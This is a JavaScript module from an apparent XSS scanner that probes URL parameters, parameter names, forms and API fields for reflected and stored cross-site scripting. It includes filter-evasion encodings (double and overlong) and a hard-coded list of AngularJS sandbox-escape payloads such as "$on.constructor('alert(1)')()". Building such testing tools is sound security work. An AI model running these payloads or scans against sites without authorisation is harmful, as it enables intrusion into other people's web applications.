import { request, buildUrl, buildRawUrl, mapLimit } from '../core/requester.js';
import { detectContext } from '../core/context.js';
import { payloadsFor, payloadVariantsFor, withCanary, overlongEncode } from '../core/generator.js';
import { analyzeMarkerReflection, fingerprintFilters, filterPayloadsByProfile, describeProfile } from './fingerprint.js';

export const RAW_PREFIX = '\u0000xkm-raw\u0000';

function isRawReflection(body, payload) {
  let index = body.indexOf(payload);
  while (index !== -1) {
    let backslashes = 0;
    for (let i = index - 1; i >= 0 && body[i] === '\\'; i--) backslashes++;
    if (backslashes % 2 === 0) return true;
    index = body.indexOf(payload, index + 1);
  }
  return false;
}

async function probeAndVerify(send, evidenceUrl, onResponse, payloadFn = payloadsFor, { overlong = false, fingerprint = false } = {}) {
  const marker = `xkm${Math.random().toString(36).slice(2)}`;
  const canary = String(Math.floor(100000000 + Math.random() * 900000000));
  const probe = await send(marker);
  if (!probe.ok) return null;
  onResponse?.(probe.body);
  const reflection = analyzeMarkerReflection(probe.body, marker);
  const indices = [];
  let idx = probe.body.indexOf(marker);
  while (idx !== -1 && indices.length < 5) {
    indices.push(idx);
    idx = probe.body.indexOf(marker, idx + 1);
  }
  if (indices.length === 0) return null;
  const contexts = [...new Set(indices.map((i) => detectContext(probe.body, i)))];

  let profile = null;
  if (fingerprint) {
    profile = await fingerprintFilters(send);
  }

  const candidates = [];
  const collect = async (mode) => {
    for (const context of contexts) {
      let payloads = payloadFn(context).map((payload) => withCanary(payload, canary));
      if (profile) payloads = filterPayloadsByProfile(payloads, profile);
      for (const payload of payloads) {
        if (candidates.length >= 10) return;
        let value = payload;
        if (mode === 'double') value = encodeURIComponent(payload);
        else if (mode === 'overlong') value = RAW_PREFIX + overlongEncode(payload);
        const res = await send(value);
        if (!res.ok) continue;
        onResponse?.(res.body);
        if (isRawReflection(res.body, payload)) {
          candidates.push({
            context,
            payload,
            canary,
            url: evidenceUrl(value),
            ...(mode === 'double' ? { doubleEncoded: true } : {}),
            ...(mode === 'overlong' ? { overlong: true } : {}),
          });
        }
      }
    }
  };
  await collect('raw');
  if (candidates.length === 0) await collect('double');
  if (candidates.length === 0 && overlong) await collect('overlong');
  if (candidates.length === 0)
    return { context: contexts[0], vulnerable: false, url: evidenceUrl(marker), reflection, filterProfile: profile, profileDescription: profile ? describeProfile(profile) : undefined };
  const first = candidates[0];
  return {
    context: first.context,
    payload: first.payload,
    canary,
    vulnerable: true,
    url: first.url,
    reflection,
    filterProfile: profile,
    profileDescription: profile ? describeProfile(profile) : undefined,
    ...(first.doubleEncoded ? { doubleEncoded: true } : {}),
    candidates,
  };
}

export async function scanParam(baseUrl, param, { onResponse, fingerprint = false } = {}) {
  const rawUrl = (raw) => buildRawUrl(baseUrl, param, raw);
  const result = await probeAndVerify(
    (value) => (value.startsWith(RAW_PREFIX) ? request(rawUrl(value.slice(RAW_PREFIX.length))) : request(buildUrl(baseUrl, param, value))),
    (value) => (value.startsWith(RAW_PREFIX) ? rawUrl(value.slice(RAW_PREFIX.length)) : buildUrl(baseUrl, param, value)),
    onResponse,
    payloadVariantsFor,
    { overlong: true, fingerprint }
  );
  if (!result) return null;
  const control = new URL(baseUrl);
  control.searchParams.delete(param);
  return { param, controlUrl: control.toString(), ...result };
}

const SKIPPED_FIELD_TYPES = new Set(['file', 'submit', 'button', 'image', 'reset']);

function fieldType(form, field) {
  return form.types?.[field] || 'text';
}

function scanableField(form, field) {
  const type = fieldType(form, field);
  if (SKIPPED_FIELD_TYPES.has(type) || form.disabled?.[field]) return false;
  if ((type === 'checkbox' || type === 'radio') && !form.checked?.[field]) return false;
  return true;
}

function actualFieldValue(form, field) {
  if (Object.prototype.hasOwnProperty.call(form.values || {}, field)) return String(form.values[field]);
  const type = fieldType(form, field);
  const pattern = form.patterns?.[field] || '';
  if (type === 'email' || pattern.includes('@')) return 'test@example.com';
  if (pattern.includes('http')) return 'https://example.com';
  if (type === 'number' || type === 'range') return form.min?.[field] || '1';
  if (type === 'checkbox' || type === 'radio') return form.values?.[field] || 'on';
  return '';
}

function formEntries(form, target, value) {
  const entries = [];
  for (const field of form.fields) {
    if (!scanableField(form, field)) continue;
    entries.push([field, field === target ? value : actualFieldValue(form, field)]);
  }
  return entries;
}

function formRequest(form, target, value) {
  const entries = formEntries(form, target, value);
  const method = form.method || 'POST';
  const contentType = form.contentType || form.enctype || 'application/x-www-form-urlencoded';
  const enctype = contentType.toLowerCase().split(';')[0];
  const format = (form.bodyFormat || enctype).toLowerCase();
  const jsonFormat = format === 'application/json' || format === 'json' || /^application\/[\w.-]+\+json$/.test(format);
  let body;
  if (jsonFormat) {
    body = JSON.stringify(Object.fromEntries(entries));
  } else if (format === 'multipart/form-data' || format === 'multipart') {
    const data = new FormData();
    for (const [field, fieldValue] of entries) data.append(field, String(fieldValue));
    return { method, body: data };
  } else if (format === 'text/plain' || format === 'text') {
    body = entries.map(([field, fieldValue]) => `${field}=${fieldValue}`).join('\r\n');
  } else if (format === 'application/x-www-form-urlencoded' || format === 'form') {
    const data = new URLSearchParams();
    for (const [field, fieldValue] of entries) data.append(field, String(fieldValue));
    body = data.toString();
  } else {
    return null;
  }
  return {
    method,
    headers: enctype === 'multipart/form-data' ? {} : { 'content-type': contentType },
    body,
  };
}

export async function scanPostParam(form, field, { onResponse } = {}) {
  const uniq = String(Math.floor(100000000 + Math.random() * 900000000));
  const uniquePayloads = (list) => list.map((p) => withCanary(p, uniq));
  const send = (value) => {
    const options = formRequest(form, field, value);
    if (!options) return Promise.resolve({ ok: false, error: 'unsupported form encoding' });
    return request(form.action, options);
  };
  const result = await probeAndVerify(send, () => form.action, onResponse, payloadVariantsFor);

  const checkStored = !form.skipStoredCheck && (form.method || 'POST') === 'POST';
  for (const payload of (checkStored ? uniquePayloads(payloadVariantsFor('html').slice(0, 2)) : [])) {
    const submit = await send(payload);
    if (!submit.ok) continue;
    onResponse?.(submit.body);
    const viewUrl = form.pageUrl || form.action;
    const view = await request(viewUrl);
    if (!view.ok) continue;
    onResponse?.(view.body);
    if (isRawReflection(view.body, payload)) {
      const idx = view.body.indexOf(payload);
      return {
        param: field,
        form: form.action,
        method: form.method || 'POST',
        stored: true,
        vulnerable: true,
        context: detectContext(view.body, idx),
        payload,
        canary: uniq,
        url: viewUrl,
      };
    }
  }

  if (!result) return null;
  return { param: field, form: form.action, method: form.method || 'POST', ...result };
}

export async function scanParams(baseUrl, params, { limit = 5, onResponse, fingerprint = false } = {}) {
  const findings = [];
  let next = 0;
  async function worker() {
    while (next < params.length) {
      const param = params[next++];
      const result = await scanParam(baseUrl, param, { onResponse, fingerprint });
      if (result) findings.push(result);
    }
  }
  await Promise.all(Array.from({ length: Math.min(limit, params.length) }, worker));
  return findings;
}

const NAME_EXPRESSION_PAYLOADS = [
  'alert(1)',
  "$on.constructor('alert(1)')()",
  '$on.constructor(String.fromCharCode(97,108,101,114,116,40,49,41))()',
  'toString().constructor.prototype.charAt=[].join;[1]|orderBy:toString().constructor.fromCharCode(120,61,49,125,32,125,32,125,59,97,108,101,114,116,40,49,41,47,47)',
];

function buildNameUrl(baseUrl, triggerParam, name, value = 'x') {
  const u = new URL(baseUrl);
  if (triggerParam && !u.searchParams.has(triggerParam)) u.searchParams.set(triggerParam, '1');
  u.searchParams.append(name, value);
  return u.toString();
}

export async function scanParamNames(baseUrl, params, { limit = 3, maxNames = Infinity, onResponse } = {}) {
  const findings = [];
  const jobs = params.slice(0, maxNames);
  let next = 0;
  async function worker() {
    while (next < jobs.length) {
      const trigger = jobs[next++];
      const marker = `xkm${Math.random().toString(36).slice(2)}`;
      const probe = await request(buildNameUrl(baseUrl, trigger, marker));
      if (!probe.ok) continue;
      onResponse?.(probe.body);
      const idx = probe.body.indexOf(marker);
      if (idx === -1) continue;
      const context = detectContext(probe.body, idx);
      const canary = String(Math.floor(100000000 + Math.random() * 900000000));
      const payloads = [...payloadVariantsFor(context), ...NAME_EXPRESSION_PAYLOADS].map((p) => withCanary(p, canary));
      let matched = 0;
      for (const payload of payloads) {
        if (matched >= 3) break;
        const url = buildNameUrl(baseUrl, trigger, payload);
        const res = await request(url);
        if (!res.ok) continue;
        onResponse?.(res.body);
        if (isRawReflection(res.body, payload)) {
          findings.push({ param: payload, payload, canary, triggerParam: trigger, viaName: true, context, vulnerable: true, url });
          matched++;
        }
      }
    }
  }
  await Promise.all(Array.from({ length: Math.min(limit, jobs.length) }, worker));
  return findings;
}

export async function scanApis(apis, { limit = 5, onResponse, fingerprint = false } = {}) {
  const jobs = [];
  for (const api of apis) {
    for (const field of api.fields || []) jobs.push({ api, field });
  }
  return mapLimit(jobs, limit, async ({ api, field }) => {
    if (api.method === 'GET') {
      const results = await scanParams(api.url, [field], { limit: 1, onResponse, fingerprint });
      return results[0] ? { ...results[0], api: true } : null;
    }
    if (!api.enctype || !api.bodyFormat || api.bodyFormat === 'unknown') return null;
    const result = await scanPostParam({
      action: api.url,
      method: api.method,
      enctype: api.enctype,
      contentType: api.contentType,
      bodyFormat: api.bodyFormat,
      fields: api.fields,
      values: api.values || {},
      types: {},
      pageUrl: api.pageUrl,
      skipStoredCheck: true,
    }, field, { onResponse });
    return result ? { ...result, api: true } : null;
  });
}

export async function scanPostForms(forms, { limit = 5, maxFieldsPerForm = Infinity, onResponse } = {}) {
  const postForms = forms.filter((f) => f.method !== 'GET');
  const jobs = [];
  for (const form of postForms) {
    const fields = form.fields.filter((field) => scanableField(form, field));
    for (const field of fields.slice(0, maxFieldsPerForm)) {
      jobs.push({ form, field });
    }
  }
  return mapLimit(jobs, limit, async ({ form, field }) => scanPostParam(form, field, { onResponse }));
}
